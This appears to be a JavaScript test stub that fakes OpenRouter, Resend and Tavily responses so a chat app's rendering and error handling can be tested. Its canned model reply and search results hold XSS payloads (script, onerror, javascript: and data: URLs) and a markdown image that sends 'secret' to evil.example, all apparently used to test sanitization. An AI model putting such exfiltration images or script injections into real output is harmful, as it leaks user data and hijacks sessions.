// Preloaded into the test server: stands in for OpenRouter and Resend.
import { appendFileSync } from "node:fs";

const realFetch = globalThis.fetch;
const REPLY = [
  "## Reversing a list\n\nUse `reversed()`. See [the docs](https://docs.python.org).",
  "```python\ndef newest(items):\n    return items[::-1]\n```",
  "| Method | Copies |\n| --- | --- |\n| slice | yes |",
  "![pixel](https://evil.example/leak.png?q=secret)",
  "<img src=x onerror=\"window.pwned=1\"><script>window.pwned=1</script><iframe src=\"https://evil.example\"></iframe>",
  "[click me](javascript:window.pwned=1) [data](data:text/html,<script>window.pwned=1</script>)",
  "Done.",
].join("\n\n");

globalThis.fetch = async (input, init) => {
  const url = String(input?.url ?? input);
  if (url.includes("api.resend.com")) {
    appendFileSync(process.env.STUB_MAIL, `${init.body}\n`);
    return Response.json({ id: "stub" });
  }
  if (url.includes("api.tavily.com")) {
    if (init.body.includes("FAIL_SEARCH")) return Response.json({ detail: "plan limit" }, { status: 432 });
    return Response.json({
      results: [
        { title: "<img src=x onerror=window.pwned=1>Python docs", url: "https://docs.python.org/3/", content: "Lists" },
        { title: "Bad link", url: "javascript:window.pwned=1", content: "x" },
      ],
    });
  }
  if (!url.includes("openrouter.ai")) return realFetch(input, init);

  const body = JSON.parse(init.body);
  const base = { id: "x", created: 1, model: body.model, provider: "stub" };
  const usage = { prompt_tokens: 11, completion_tokens: 7, total_tokens: 18 };
  const last = JSON.stringify(body.messages.at(-1));
  if (last.includes("FAIL_MODEL")) {
    return Response.json({ error: { message: "upstream-internal-detail", code: 400 } }, { status: 400 });
  }
  const slow = last.includes("slow");
  const parts = slow ? Array.from({ length: 200 }, (_, i) => `word${i} `) : REPLY.match(/[\s\S]{1,60}/g);
  const event = (delta, finish_reason, extra) =>
    new TextEncoder().encode(
      `data: ${JSON.stringify({ ...base, object: "chat.completion.chunk", choices: [{ index: 0, delta, finish_reason }], ...extra })}\n\n`,
    );
  return new Response(
    new ReadableStream({
      async start(stream) {
        try {
          for (const content of parts) {
            if (init.signal?.aborted) throw init.signal.reason;
            stream.enqueue(event({ role: "assistant", content }, null));
            if (slow) await new Promise((r) => setTimeout(r, 100));
          }
          stream.enqueue(event({}, "stop", { usage }));
          stream.close();
        } catch (error) {
          stream.error(error);
        }
      },
    }),
    { headers: { "Content-Type": "text/event-stream" } },
  );
};
